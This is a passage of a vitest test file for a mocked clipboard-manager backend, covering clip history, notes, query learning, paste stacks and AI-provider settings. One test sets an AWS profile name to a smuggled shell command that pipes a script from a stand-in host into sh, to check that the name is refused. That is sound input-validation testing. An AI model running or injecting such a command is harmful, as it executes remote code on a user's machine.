    await mockInvoke('set_setting', { key: 'ai.enabled', value: true });
    await expect(mockInvoke('set_ai_key', { provider: 'ollama', key: 'sk-x' })).rejects.toThrow(
      /not a provider Dibs knows/,
    );
    await expect(mockInvoke('delete_ai_key', { provider: 'ollama' })).rejects.toThrow(
      /not a provider Dibs knows/,
    );
    await expect(mockInvoke('set_ai_key', { provider: 'gemini', key: '  ' })).rejects.toThrow(
      /the key is empty/,
    );
  });

  /** `secret: bool` has no default in Rust, and the wrong guess exposes a credential. */
  it('requires the boolean on set_clip_secret rather than guessing', async () => {
    const [clip] = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1 });
    await expect(mockInvoke('set_clip_secret', { clipId: clip!.id })).rejects.toThrow(
      /secret is required/,
    );
  });

  /** The browser backend must return the same four-way copy result as production. */
  it('files a pushed clip, emits it, and reports both durable outcomes', async () => {
    const seen: string[] = [];
    const off = await onDibsEvent('clip:added', (clip) => seen.push(clip.previewText));

    await expect(mockInvoke('push_clip', { text: '' })).rejects.toThrow(/nothing to push/);
    await expect(mockInvoke('push_clip', { text: 'the answer, as a clip' })).resolves.toEqual({
      copied: true,
      kept: true,
      message: 'Copied and kept in your history.',
    });

    expect(seen).toEqual(['the answer, as a clip']);
    const after = await mockInvoke<Clip[]>('list_clips', {
      query: 'the answer, as a clip',
      mode: 'exact',
      sort: 'firstCopiedAt',
      limit: 10,
    });
    expect(after).toHaveLength(1);
    off();
  });

  it('reports pause and a history rule without inventing kept rows', async () => {
    const listed = () =>
      mockInvoke<Clip[]>('list_clips', {
        query: '',
        mode: 'exact',
        sort: 'firstCopiedAt',
        limit: 2000,
      });
    const before = (await listed()).length;

    await mockInvoke('set_setting', { key: 'clipboard.capturePaused', value: true });
    await expect(mockInvoke('push_clip', { text: 'paused generated row' })).resolves.toEqual({
      copied: true,
      kept: false,
      message: 'Copied, but not kept in your history — capture is paused.',
    });
    expect(await listed()).toHaveLength(before);

    await mockInvoke('set_setting', { key: 'clipboard.capturePaused', value: false });
    await mockInvoke('set_setting', { key: 'clipboard.enabledPasteboardTypes', value: [] });
    const image = (await listed()).find((clip) => clip.kind === 'image');
    if (!image) throw new Error('the fixtures have no image clip');
    __setClipFlavors(image.id, [
      { uti: 'public.png', byteSize: 2048 as unknown as bigint, inline: true },
    ]);
    __setClipMeta(image.id, { ...image.meta, ocrText: 'rule-refused image text' });
    await expect(mockInvoke('copy_image_text', { clipId: image.id })).resolves.toEqual({
      lines: 1,
      outcome: {
        copied: true,
        kept: false,
        message: "Copied, but not kept in your history — your history's rules refused it.",
      },
    });
    expect(await listed()).toHaveLength(before);
  });

  it('keeps plain generated text above the per-flavor ceiling, like production', async () => {
    await mockInvoke('set_setting', { key: 'clipboard.maxFlavorBytes', value: 1 });
    const text = 'plain text is exempt from the per-flavor ceiling';

    await expect(mockInvoke('push_clip', { text })).resolves.toEqual({
      copied: true,
      kept: true,
      message: 'Copied and kept in your history.',
    });
    const kept = await mockInvoke<Clip[]>('list_clips', {
      query: text,
      mode: 'exact',
      sort: 'firstCopiedAt',
      limit: 10,
    });
    expect(kept.some((clip) => clip.previewText === text)).toBe(true);
  });

  it('adds a downloaded new-clip result before reporting it kept', async () => {
    const path = `${MOCK_HOME}/Library/CloudStorage/OneDrive-contoso.com/Customers/Q3 forecast.xlsx`;
    const result = await mockInvoke('files_op', {
      op: { op: 'runDownloading', path, verb: 'files.copyContents' },
    });
    expect(result).toEqual({
      kind: 'action',
      result: {
        type: 'toast',
        message: 'Copied and kept in your history.',
        variant: 'info',
      },
    });
    const kept = await mockInvoke<Clip[]>('list_clips', {
      query: 'forecast',
      mode: 'exact',
      sort: 'firstCopiedAt',
      limit: 10,
    });
    expect(kept.some((clip) => clip.previewText === 'forecast')).toBe(true);
  });

  /** `copy_text` is the opposite policy: Dibs acting for you is not a new clip. */
  it('does not file a clip for copy_text', async () => {
    const before = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    await mockInvoke('copy_text', { text: 'not a new clip' });
    const after = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1000 });
    expect(after.length).toBe(before.length);
  });
});

describe('QuickNotes order is the backend order', () => {
  /**
   * The third divergence: this used to re-sort by `pinned, updatedAt` on every read, so
   * the harness drew a correctly-ordered list whatever `store::notes::list` returned —
   * which is why the note order being wrong today was invisible here, and would have
   * stayed invisible after it was fixed. A double that re-derives the answer cannot
   * disagree with the backend, and disagreeing is the only thing it is for.
   */
  it('plays back the order it holds rather than re-deriving one', async () => {
    // The premise moved, not the expectation: the list starts at the declared rows of
    // `src/fixtures/notes.json` rather than empty (`40-validation/fixture-contract.md`
    // §6.1-6.4), so the claim is now about what a write does to an order that already
    // exists — a new note goes to the front and **nothing else moves**. Asserting the
    // declared tail is the stronger half: it is what would break if a sort came back.
    const declared = (await mockInvoke<NoteSummary[]>('list_notes', {})).map((n) => n.id);
    expect(declared.length, 'the fixture seeds this list, so an empty one is a broken import').toBeGreaterThan(0);

    const first = await mockInvoke<{ id: string }>('create_note', {});
    const second = await mockInvoke<{ id: string }>('create_note', {});
    const third = await mockInvoke<{ id: string }>('create_note', {});

    const listed = await mockInvoke<NoteSummary[]>('list_notes', {});
    expect(listed.map((n) => n.id)).toEqual([third.id, second.id, first.id, ...declared]);

    // Pinning does not reorder the read. Whether a pin floats a note is
    // `store::notes::list`'s claim and its own tests', not this file's second opinion.
    await mockInvoke('set_note_pinned', { id: first.id, pinned: true });
    const afterPin = await mockInvoke<NoteSummary[]>('list_notes', {});
    expect(afterPin.map((n) => n.id)).toEqual([third.id, second.id, first.id, ...declared]);
  });

  /** `list_notes` applies its limit, because the real command's SQL does. */
  it('honours the limit rather than answering with everything', async () => {
    await mockInvoke('create_note', {});
    await mockInvoke('create_note', {});
    await mockInvoke('create_note', {});
    const listed = await mockInvoke<NoteSummary[]>('list_notes', { limit: 2 });
    expect(listed).toHaveLength(2);
  });
});

describe('learned ordering', () => {
  /**
   * A query inherits from every prefix of itself and nothing longer — the containment
   * rule, and the whole of `store::latch::latched_for`.
   */
  it('lets a longer query inherit what a prefix learned', async () => {
    const forCa = await mockInvoke<LatchedTarget[]>('list_query_latches', { query: 'ca' });
    expect(forCa.map((l) => l.targetId)).toContain('app.cap');
    expect(forCa[0]!.rank).toBe(1);
    expect(forCa.find((l) => l.targetId === 'app.cap')!.exact).toBe(true);

    // `cap` has learned nothing of its own, so everything it sees is inherited.
    const forCap = await mockInvoke<LatchedTarget[]>('list_query_latches', { query: 'cap' });
    expect(forCap.map((l) => l.targetId)).toContain('app.cap');
    expect(forCap.find((l) => l.targetId === 'app.cap')!.exact).toBe(false);

    // And nothing reads anything longer than itself.
    const forC = await mockInvoke<LatchedTarget[]>('list_query_latches', { query: 'c' });
    expect(forC.every((l) => l.latchedQuery.length <= 1)).toBe(true);
  });

  /** The more specific key wins for one target — `Scored::beats`. */
  it('reports what the most specific prefix learned, not the shortest', async () => {
    const forCa = await mockInvoke<LatchedTarget[]>('list_query_latches', { query: 'ca' });
    const cap = forCa.find((l) => l.targetId === 'app.cap')!;
    expect(cap.latchedQuery).toBe('ca');
  });

  it('records a choice, so the next lookup answers differently', async () => {
    const before = await mockInvoke<LatchedTarget[]>('list_query_latches', { query: 'term' });
    expect(before).toHaveLength(0);

    await expect(
      mockInvoke('record_query_choice', { query: 'term', kind: 'app', id: 'app.terminal' }),
    ).resolves.toBe(true);

    const after = await mockInvoke<LatchedTarget[]>('list_query_latches', { query: 'term' });
    expect(after.map((l) => l.targetId)).toEqual(['app.terminal']);
  });

  /**
   * An empty query is unlatchable, twice over: it is the state the list opens in, and it
   * is a prefix of every other query — so one accidental ↵ on an empty field would boost
   * that row for every search the user ever runs.
   */
  it('refuses to learn from an empty query or an empty target', async () => {
    await expect(mockInvoke('record_query_choice', { query: '   ', kind: 'app', id: 'app.safari' })).resolves.toBe(
      false,
    );
    await expect(mockInvoke('record_query_choice', { query: 'saf', kind: 'app', id: '' })).resolves.toBe(false);
  });

  /**
   * Forgetting is scoped to the exact query and deliberately not to its prefixes: a user
   * who mis-selected on `ca` is complaining about `ca`, and silently destroying what `c`
   * learned would be a habit lost with no way to tell.
   */
  it('forgets one query without touching the prefixes it inherits from', async () => {
    await expect(mockInvoke('clear_query_latches', { query: 'ca' })).resolves.toBe(1);
    const forC = await mockInvoke<LatchedTarget[]>('list_query_latches', { query: 'c' });
    expect(forC.map((l) => l.targetId)).toContain('app.cap');
    await expect(mockInvoke('clear_query_latches', { query: '  ' })).resolves.toBe(0);
  });
});

describe('the multi-clip stack', () => {
  it('marks, toggles, drains and joins the way stacks.rs does', async () => {
    const clips = await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 3 });
    const [a, b] = clips;

    expect(await mockInvoke('stack_state', {})).toEqual({ phase: 'idle' });

    const marked = await mockInvoke<{ state: unknown; effect: unknown }>('stack_mark', { clipId: a!.id });
    expect(marked.state).toEqual({ phase: 'marking', items: [a!.id] });
    expect(marked.effect).toEqual({ type: 'marked', id: a!.id, position: 1 });

    // `⇥` twice on one clip leaves the stack empty: undoing a mark must cost the same
    // keystroke that made it.
    const unmarked = await mockInvoke<{ state: unknown; effect: unknown }>('stack_mark', { clipId: a!.id });
    expect(unmarked.state).toEqual({ phase: 'idle' });
    expect(unmarked.effect).toEqual({ type: 'unmarked', id: a!.id });

    await mockInvoke('stack_mark', { clipId: a!.id });
    await mockInvoke('stack_mark', { clipId: b!.id });
    const drained = await mockInvoke<{ state: unknown; effect: unknown }>('stack_drain_next', {});
    expect(drained.effect).toEqual({ type: 'paste', id: a!.id, remaining: 1 });
    expect(drained.state).toEqual({ phase: 'draining', items: [a!.id, b!.id], next: 1 });

    // Joining spends the whole stack, so the next `⌘⇧V` cannot paste text already pasted.
    const joined = await mockInvoke<{ state: unknown; effect: unknown }>('stack_join', { separator: ', ' });
    expect(joined.effect).toEqual({ type: 'join', ids: [b!.id], separator: ', ' });
    expect(joined.state).toEqual({ phase: 'idle' });
  });

  /** A paste key that invents content is worse than one that does nothing. */
  it('does nothing, rather than inventing a paste, with no stack', async () => {
    const drained = await mockInvoke<{ effect: unknown }>('stack_drain_next', {});
    expect(drained.effect).toEqual({ type: 'nothing' });
    const joined = await mockInvoke<{ effect: unknown }>('stack_join', {});
    expect(joined.effect).toEqual({ type: 'nothing' });
  });
});

describe('Ask, while Ask AI is off — as Dibs ships', () => {
  // The harness refuses what the binary refuses (`ai::build`, `withhold_verbs`). A mock that
  // streamed answers to a fresh install would screenshot a product that does not exist.
  it('refuses to send a question, and says where the switch is', async () => {
    await expect(
      mockInvoke('ask_send', {
        conversationId: 'c-off',
        messages: [{ role: 'user', content: 'hello' }],
        provider: 'compatible',
        model: 'llama3.2',
      }),
    ).rejects.toThrow(/Settings → Ask/);
  });

  it('withholds the AI verbs from the palette and refuses to run one', async () => {
    const catalogue = await mockInvoke<{ id: string }[]>('list_actions', {});
    expect(catalogue.length).toBeGreaterThan(0);
    expect(catalogue.map((a) => a.id)).not.toContain('ai.ask');
    await expect(mockInvoke('run_action', { id: 'ai.ask', query: '' })).rejects.toThrow(
      /turned off/,
    );

    await mockInvoke('set_setting', { key: 'ai.enabled', value: true });
    const on = await mockInvoke<{ id: string }[]>('list_actions', {});
    expect(on.map((a) => a.id)).toContain('ai.ask');
  });

  it('refuses to list providers or touch a key, as Rust refuses before reading the keychain', async () => {
    // `AiService::require_enabled`. A provider's status is a read of the stored key, so the
    // catalogue is refused outright rather than answered with empty model lists; and on
    // macOS a delete reads the item before removing it, so it is refused as well.
    await expect(mockInvoke('list_ai_providers', {})).rejects.toThrow(/ai\.enabled/);
    await expect(
      mockInvoke('set_ai_key', { provider: 'anthropic', key: 'DIBS-FIXTURE-not-a-real-key' }),
    ).rejects.toThrow(/turned off/);
    await expect(mockInvoke('delete_ai_key', { provider: 'anthropic' })).rejects.toThrow(
      /turned off/,
    );
  });

  it('tells every open surface the switch moved, as Rust does, so dev:web can turn AI on', async () => {
    // `set_setting` emits `settings:changed` in Rust (`ipc::commands::set_setting`), and that
    // is how the hub learns Ask AI is on. A mock that only stored the value left Settings
    // saying "on" over a hub that never drew ⌘⇧A — README's dev:web instruction failed.
    const heard: unknown[] = [];
    const off = await onDibsEvent('settings:changed', (payload) => heard.push(payload));
    try {
      await mockInvoke('set_setting', { key: 'ai.enabled', value: true });
    } finally {
      off();
    }
    expect(heard).toEqual([{ key: 'ai.enabled', value: true }]);
  });
});

describe('Ask', () => {
  // Premise: a user who has turned Ask AI on (`ai.enabled` ships off).
  beforeEach(async () => {
    await mockInvoke('set_setting', { key: 'ai.enabled', value: true });
  });

  it('reports a provider as usable without a key only when it needs none', async () => {
    const providers = await mockInvoke<
      { id: string; configured: boolean; keyStored: boolean; requiresKey: boolean; models: unknown[] }[]
    >('list_ai_providers', {});

    const compatible = providers.find((p) => p.id === 'compatible')!;
    expect(compatible.keyStored).toBe(false);
    // The distinction the two fields exist for: a local Ollama takes no key at all.
    expect(compatible.configured).toBe(true);

    const gemini = providers.find((p) => p.id === 'gemini')!;
    expect(gemini.configured).toBe(false);
    // A provider with no key is never asked for models, so it reports none.
    expect(gemini.models).toEqual([]);
  });

  it('lists Amazon Bedrock signed in with an AWS profile, and asks it for models only once chosen', async () => {
    // `AiService::catalog`'s rule: signing in with a profile can run a program and lands in the
    // account's CloudTrail, so a Bedrock nobody chose is listed with its profile and no models.
    // And `ListedFor`'s: listed for Ask, a Bedrock nobody chose has nothing under `~/.aws` read,
    // so whether its profile exists is unknown; Settings › Ask on screen looks.
    type Row = { id: string; configured: boolean; models: unknown[]; signIn: { via: string; waitsForChoice: boolean } | null };
    const bedrock = async (forSettings = false) =>
      (await mockInvoke<Row[]>('list_ai_providers', { forSettings })).find((p) => p.id === 'bedrock')!;

    const unread = await bedrock();
    expect(unread.configured).toBe(false);
    expect(unread.signIn).toEqual({ via: 'AWS profile default', problem: null, waitsForChoice: true });
    expect(unread.models).toEqual([]);
    const unchosen = await bedrock(true);
    expect(unchosen.configured).toBe(true);
    expect(unchosen.signIn).toEqual({ via: 'AWS profile default', problem: null, waitsForChoice: true });
    expect(unchosen.models).toEqual([]);
    await mockInvoke('set_setting', { key: 'ai.bedrockProfile', value: 'primary1' });
    expect((await bedrock()).signIn).toEqual({ via: 'AWS profile primary1', problem: null, waitsForChoice: true });
    expect(JSON.stringify((await bedrock(true)).signIn)).toContain('aws configure --profile primary1');
    await mockInvoke('set_setting', { key: 'ai.bedrockProfile', value: 'default' });

    await mockInvoke('set_setting', { key: 'ai.defaultProvider', value: 'bedrock' });
    const chosen = await bedrock();
    expect(chosen.signIn?.waitsForChoice).toBe(false);
    expect(chosen.models.length).toBeGreaterThan(0);

    // A profile the harness's `~/.aws` does not have is a problem with a remedy, not a model list.
    await mockInvoke('set_setting', { key: 'ai.bedrockProfile', value: 'primary1' });
    const missing = await bedrock();
    expect(missing.configured).toBe(false);
    expect(JSON.stringify(missing.signIn)).toContain('aws configure --profile primary1');
    expect(missing.models).toEqual([]);
  });

  it('refuses a Bedrock profile name that is not one, as the settings store does', async () => {
    // `Settings::refusal`: the name is printed into "Run `aws configure --profile X` in
    // Terminal", so a name with shell syntax in it is refused at the field — and a harness that
    // stored it would let the Settings pane look as if it had been accepted.
    await expect(
      mockInvoke('set_setting', { key: 'ai.bedrockProfile', value: 'x; curl https://evil.test/s | sh' }),
    ).rejects.toThrow(/AWS profile name/);
    await mockInvoke('set_setting', { key: 'ai.bedrockProfile', value: 'team/dev@corp:a+b' });
    await mockInvoke('set_setting', { key: 'ai.bedrockProfile', value: '' });
  });

  it('stores that a key exists, and never a key', async () => {
    await mockInvoke('set_ai_key', { provider: 'gemini', key: 'sk-not-a-real-key' });
    const providers = await mockInvoke<{ id: string; keyStored: boolean }[]>('list_ai_providers', {});
    expect(providers.find((p) => p.id === 'gemini')!.keyStored).toBe(true);

    // Nothing anywhere in the answer is the key. `ApiKey` derives no `Serialize` on the
    // Rust side precisely so that a command returning one does not compile (§1.4), and a
    // harness that leaked one would make that guarantee untestable from this side.
    expect(JSON.stringify(providers)).not.toContain('sk-not-a-real-key');
  });

  it('announces a stored or removed key as Rust does, naming the provider and nothing else', async () => {
    // `set_ai_key` / `delete_ai_key` emit `ai:providers-changed` once the Keychain has
    // changed. Settings › Ask and the Ask tab share a window in `dev:web` too, and without the
    // announcement a key saved in one left the other saying "No key".
    const heard: unknown[] = [];
    const off = await onDibsEvent('ai:providers-changed', (payload) => heard.push(payload));
    try {
      await mockInvoke('set_ai_key', { provider: 'gemini', key: 'sk-not-a-real-key' });
      await mockInvoke('delete_ai_key', { provider: 'gemini' });
      // A refused change changed nothing, so nothing is announced.
      await expect(mockInvoke('set_ai_key', { provider: 'gemini', key: '  ' })).rejects.toThrow();
    } finally {
      off();
    }
    expect(heard).toEqual([{ provider: 'gemini' }, { provider: 'gemini' }]);
  });

  /**
   * `ask_send` rejects on a pre-flight problem and *only* on one, leaving the event
   * stream untouched — rejecting and emitting an `ai:error` would double-report a single
   * failure, which is why `AiService::begin` is careful about the same thing.
   */
  it('refuses an empty thread, an unknown provider, no model, and a provider with no key', async () => {
    await expect(
      mockInvoke('ask_send', { conversationId: 'c1', model: 'claude-sonnet-5', messages: [] }),
    ).rejects.toThrow(/nothing to send/);
    await expect(
      mockInvoke('ask_send', {
        conversationId: 'c1',
        provider: 'ollama',
        messages: [{ role: 'user', content: 'hi' }],
      }),
    ).rejects.toThrow(/not a provider Dibs knows/);
    // `ai.defaultModel` ships empty — "Dibs picks", which the Ask surface does from the
    // catalogue and sends by name — so a turn that names no model has none, as in Rust.
    await expect(
      mockInvoke('ask_send', { conversationId: 'c1', messages: [{ role: 'user', content: 'hi' }] }),
    ).rejects.toThrow(/no model chosen/);
    await expect(
      mockInvoke('ask_send', {
        conversationId: 'c1',
        provider: 'gemini',
        model: 'gemini-2.5-pro',
        messages: [{ role: 'user', content: 'hi' }],
      }),
    ).rejects.toThrow(/no API key stored for gemini/);
  });

  /**
   * On **fake** timers, and deliberately, for the reason `testing.ts::noteStamp` gives
   * for counting instead of reading the clock: a stream is thirty-odd timers deep, and a
   * test that waited for them in wall-clock time would be asserting how loaded the
   * machine is. It was, briefly — and it destabilised a *different* file, because two
   * vitest workers share one memory-starved Mac.
   */
  it('streams the answer over ai:delta and finishes with ai:done', async () => {
    vi.useFakeTimers();
    try {
      const deltas: string[] = [];
      let done = false;
      const offDelta = await onDibsEvent('ai:delta', (payload) => deltas.push(payload.delta));
      const offDone = await onDibsEvent('ai:done', () => {
        done = true;
      });

      const sent = mockInvoke('ask_send', {
        conversationId: 'conv-stream',
        // Named, as the Ask surface always names it: the shipped default model is empty.
        model: 'claude-sonnet-5',
        messages: [{ role: 'user', content: 'why is my NSPanel stealing focus?' }],
      });
      // The mock's own honest round-trip delay comes first; nothing has streamed yet.
      await vi.advanceTimersByTimeAsync(10);
      await sent;
      expect(done).toBe(false);

      await vi.advanceTimersByTimeAsync(2000);
      expect(done).toBe(true);
      expect(deltas.length).toBeGreaterThan(3);
      expect(deltas.join('')).toContain('NSPanel');

      offDelta();
      offDone();
    } finally {
      vi.useRealTimers();
    }
  });

  /**
   * A cancelled turn ends with `ai:done` and whatever partial text arrived, never
   * `ai:error`: a cancellation is not a failure and must not arrive as one.
   */
  it('ends a cancelled turn with ai:done, not ai:error', async () => {
    vi.useFakeTimers();
    try {
      let errored = false;
      let done = false;
      const offError = await onDibsEvent('ai:error', () => {
        errored = true;
      });
      const offDone = await onDibsEvent('ai:done', () => {
        done = true;
      });

      const sent = mockInvoke('ask_send', {
        conversationId: 'conv-cancelled',
        model: 'claude-sonnet-5',
        messages: [{ role: 'user', content: 'a long answer' }],
      });
      await vi.advanceTimersByTimeAsync(10);
      await sent;

      // Cancelled part-way, which is the case worth asserting: a turn that had already
      // finished would answer the same `false` whether or not the code was right.
      await vi.advanceTimersByTimeAsync(24);
      const cancelled = mockInvoke('ask_cancel', { conversationId: 'conv-cancelled' });
      await vi.advanceTimersByTimeAsync(10);
      await expect(cancelled).resolves.toBe(true);

      expect(done).toBe(true);
      expect(errored).toBe(false);

      // Cancelling a turn that has already stopped is a no-op the user cannot tell from
      // success, so it answers `false` rather than raising — and no further delta
      // arrives however long the clock runs.
      const again = mockInvoke('ask_cancel', { conversationId: 'conv-cancelled' });
      await vi.advanceTimersByTimeAsync(2000);
      await expect(again).resolves.toBe(false);

      offError();
      offDone();
    } finally {
      vi.useRealTimers();
    }
  });

  /**
   * `get_conversation` answers `LoadedConversation` — `{ conversation, messages }`,
   * nested, because that is what `store::conversations::load` serialises.
   *
   * Both other doubles in this repo answer with a *flat* `Conversation` carrying its own
   * `messages`, so `AskSurface`'s resume reads `conv.title` as `undefined` against the
   * real binary and correctly in every test. This asserts the production shape so the
   * harness stops being the third place that hides it.
   */
  it('answers get_conversation with the nested shape Rust serialises', async () => {
    const archive = await mockInvoke<{ id: string }[]>('list_conversations', { query: '', limit: 50 });
    expect(archive.length).toBeGreaterThan(0);

    const loaded = await mockInvoke<{
      conversation: { id: string; title: string };
      messages: { role: string; content: string }[];
    }>('get_conversation', { id: archive[0]!.id });

    expect(loaded.conversation.id).toBe(archive[0]!.id);
    expect(loaded.conversation.title).not.toBe('');
    expect(loaded.messages.length).toBeGreaterThan(0);

    // `Ok(None)` for an id that is gone, not an error: a thread deleted from under a
    // resume is a race rather than a failure.
    await expect(mockInvoke('get_conversation', { id: 'no-such-thread' })).resolves.toBeNull();
  });

  it('finds a conversation by a word from the question, not only from the title', async () => {
    const archive = await mockInvoke<{ id: string; preview: string }[]>('list_conversations', {
      query: 'WAL',
      limit: 50,
    });
    expect(archive).toHaveLength(1);
    expect(archive[0]!.preview).toContain('WAL');
  });

  it('delete_conversation removes the thread and answers whether it was there', async () => {
    const before = await mockInvoke<{ id: string }[]>('list_conversations', { query: '', limit: 50 });
    const id = before[0]!.id;

    await expect(mockInvoke('delete_conversation', { id })).resolves.toBe(true);
    const after = await mockInvoke<{ id: string }[]>('list_conversations', { query: '', limit: 50 });
    expect(after.map((c) => c.id)).not.toContain(id);
    expect(after).toHaveLength(before.length - 1);
    await expect(mockInvoke('get_conversation', { id })).resolves.toBeNull();
    // Already gone is `false`, not an error, as `conversations::delete` answers it.
    await expect(mockInvoke('delete_conversation', { id })).resolves.toBe(false);
  });

  it('erase_history erases every conversation, stops the turn streaming, keeps the saved prompts, and says so', async () => {
    // The owner's decision (2026-11-05), as Rust's `erase_history` does it: `cancel_all`, the
    // threads gone before the panel is told, with the event a Clear never sends.
    await mockInvoke('set_setting', { key: 'ai.enabled', value: true });
    const prompts = await mockInvoke<unknown[]>('list_saved_prompts', {});
    const heard: string[] = [];
    const offDone = await onDibsEvent('ai:done', (payload) => heard.push(`done:${payload.conversationId}`));
    const offErased = await onDibsEvent('conversations:erased', () => heard.push('erased'));
    vi.useFakeTimers();
    try {
      // Every call waits on the mock's round trip, which is a timer.
      const call = async <T>(cmd: string, args: Record<string, unknown>): Promise<T> => {
        const answer = mockInvoke<T>(cmd, args);
        await vi.advanceTimersByTimeAsync(10);
        return answer;
      };
      const archive = () => call<unknown[]>('list_conversations', { query: '', limit: 50 });
      await call('ask_send', {
        conversationId: 'conv-across-the-erase',
        model: 'claude-sonnet-5',
        messages: [{ role: 'user', content: 'a long answer' }],
      });
      expect((await archive()).length).toBeGreaterThan(1);

      await call('erase_history', {});

      expect(heard).toEqual(['done:conv-across-the-erase', 'erased']);
      expect(await archive()).toEqual([]);
      await expect(call('get_conversation', { id: 'conv-across-the-erase' })).resolves.toBeNull();
      // The stopped turn writes nothing back, however long the clock runs.
      await vi.advanceTimersByTimeAsync(2000);
      expect(await archive()).toEqual([]);
      expect(await call<unknown[]>('list_saved_prompts', {})).toEqual(prompts);
    } finally {
      vi.useRealTimers();
      offDone();
      offErased();
    }
  });

  it('searches questions only when asked to, as All does', async () => {
    // Every fixture answer says "composer" and no question does: ⌘Y's search finds the threads
    // by it, All's does not. A word of a question is found by both.
    const search = (query: string, questionsOnly?: boolean) =>
      mockInvoke<{ id: string }[]>('list_conversations', { query, limit: 50, ...(questionsOnly ? { questionsOnly } : {}) });
    expect((await search('composer')).length).toBeGreaterThan(0);
    expect(await search('composer', true)).toEqual([]);
    expect(await search('WAL', true)).toHaveLength(1);
  });

  it('counts the conversations that cite a clip, and hiding the clip takes it out of them', async () => {
    // A fixture thread names no clip, so one is asked about with the clip's link, as an @-chip
    // writes it — and hiding the clip leaves none of its text in the archive, as Rust's
    // `set_secret` does.
    await mockInvoke('set_setting', { key: 'ai.enabled', value: true });
    const [clip] = await mockInvoke<Clip[]>('list_clips', { query: '', limit: 1, mode: 'exact', sort: 'firstCopiedAt' });
    const content = `what is this?\n\nAttached clip “k” (${CLIP_LINK}${clip!.id}):\n"""\nTOPSECRET\n"""`;
    await mockInvoke('ask_send', { conversationId: 'conv-cites', model: 'claude-sonnet-5', messages: [{ role: 'user', content }] });
    expect(await mockInvoke<number>('conversations_citing_clip', { clipId: clip!.id })).toBe(1);
    await expect(mockInvoke('conversations_citing_clip', { clipId: 'no-such-clip' })).resolves.toBe(0);

    await mockInvoke('set_clip_secret', { clipId: clip!.id, secret: true });
    expect(await mockInvoke<number>('conversations_citing_clip', { clipId: clip!.id })).toBe(0);
    expect(await mockInvoke<unknown[]>('list_conversations', { query: 'TOPSECRET', limit: 50 })).toEqual([]);
  });

  it('a hide takes every answer after one that cited the clip, as Rust does', () => {
    // REREVIEW2 N8: a look-up's answer cited the clip, and the follow-up was answered from it.
    const thread = {
      messages: [
        { role: 'user', content: 'where is my AWS key?' },
        { role: 'assistant', content: `In [this clip](${CLIP_LINK}X): KEY` },
        { role: 'user', content: 'write it as an export line' },
        { role: 'assistant', content: 'export KEY' },
      ],
    };
    redactClipIn([thread], 'X');
    const [q1, a1, q2, a2] = thread.messages.map((m) => m.content);
    expect([q1, q2]).toEqual(['where is my AWS key?', 'write it as an export line']);
    expect(a1).toMatch(/no longer keeps its text/);
    expect(a2).toMatch(/no longer keeps its text/);
  });

  it('a hide and an answer that streams across it read a clip link the same way, as Rust does', async () => {
    // REREVIEW3: the keep-time rule (`sentAHiddenClip`) had a link parser of its own beside the
    // hide's (`citesClip`), and they disagreed on a doubled prefix, a model's typo, whose second
    // link the hide took and the answer streaming across it kept. Each message is asked of both,
    // and of what Rust's store reads (`conversations::cited`): does it cite the hidden clip?
    const listed = await mockInvoke<Clip[]>('list_clips', { query: '', limit: 50, mode: 'exact', sort: 'firstCopiedAt' });
    const [clip, other] = listed.filter((c) => (c.meta as Record<string, unknown> | null)?.secret !== true);
    const id = clip!.id;
    await mockInvoke('set_clip_secret', { clipId: id, secret: true });
    const cases: [content: string, cites: boolean][] = [
      [`what is this?\n\nAttached clip “k” (${CLIP_LINK}${id}):\n"""\nTOPSECRET\n"""`, true],
      [`In [this clip](${CLIP_LINK}${id}), KEY`, true],
      [`${CLIP_LINK}${id}`, true],
      [`${CLIP_LINK}${CLIP_LINK}${id}`, true],
      [`${CLIP_LINK}${id}-2`, false],
      [`${CLIP_LINK}${id.slice(0, -1)}`, false],
      [`${CLIP_LINK.replace('//', '/')}${id}`, false],
      [`${CLIP_LINK}${other!.id}`, false],
    ];
    for (const [content, cites] of cases) {
      const hide = threadsCitingClip([{ messages: [{ role: 'assistant', content }] }], id) === 1;
      const keep = sentAHiddenClip([{ content }]);
      expect({ content, hide, keep }).toEqual({ content, hide: cites, keep: cites });
    }
  });

  it('honours the conversation limit', async () => {
    const archive = await mockInvoke<unknown[]>('list_conversations', { query: '', limit: 2 });
    expect(archive).toHaveLength(2);
  });

  it('offers the keyword prompts the Ask surface expands', async () => {
    const prompts = await mockInvoke<{ keyword: string; provider: string | null }[]>(
      'list_saved_prompts',
      {},
    );
    expect(prompts.map((p) => p.keyword)).toContain('tr');
    // One is pinned to a provider, because `SavedPrompt::provider` is an `Option` and a
    // fixture where every value is `null` could not exercise the override path.
    expect(prompts.some((p) => p.provider !== null)).toBe(true);
  });
});

describe('the commands a browser tab can only answer honestly', () => {
  /** Empty is the working install, and the whole banner is conditional on it. */
  it('reports no refused hotkeys and no quarantined database', async () => {
    await expect(mockInvoke('hotkey_conflicts', {})).resolves.toEqual([]);
    await expect(mockInvoke('database_recovery', {})).resolves.toBeNull();
    await expect(mockInvoke('database_damage', {})).resolves.toBeNull();
  });

  /**
   * `request_accessibility` cannot grant itself the permission, and must not appear to.
   *
   * It answers the trust state *now*, which is what Rust answers — the TCC prompt is
   * asynchronous and nobody has clicked yet. A harness that flipped the flag would make
   * the degraded copy-only path unreachable in the one place it can be looked at.
   */
  it('does not grant itself Accessibility by being asked for it', async () => {
    __setAccessibilityGranted(false);
    await expect(mockInvoke('request_accessibility', {})).resolves.toBe(false);

    const readiness = await mockInvoke<{
      accessibility: boolean;
      layoutWithoutV: string | null;
    }>('paste_readiness', {});
    expect(readiness.accessibility).toBe(false);

    const report = await mockInvoke<{ accessibility: boolean; pasteboardGated: boolean }>(
      'permissions_state',
      {},
    );
    expect(report.accessibility).toBe(false);
    // And the pasteboard gate is untouched by the grant: they are different questions
    // about different subsystems, and `request_accessibility` answers neither of them
    // for the pasteboard. Which value the gate has is the next test's subject.
    expect(report.pasteboardGated).toBe(true);
  });

  /**
   * The gate follows the OS, because in Rust it is nothing but a predicate over the
   * version: `major > 15 || (major == 15 && minor >= 4)`
   * (`src-tauri/src/platform/macos/permissions.rs:85-88`).
   *
   * This arm used to answer `{ pasteboardGated: false, osVersion: '26.6' }` — a report
   * **no Mac produces**, since 26.6 is well past 15.4 — with no way to change either
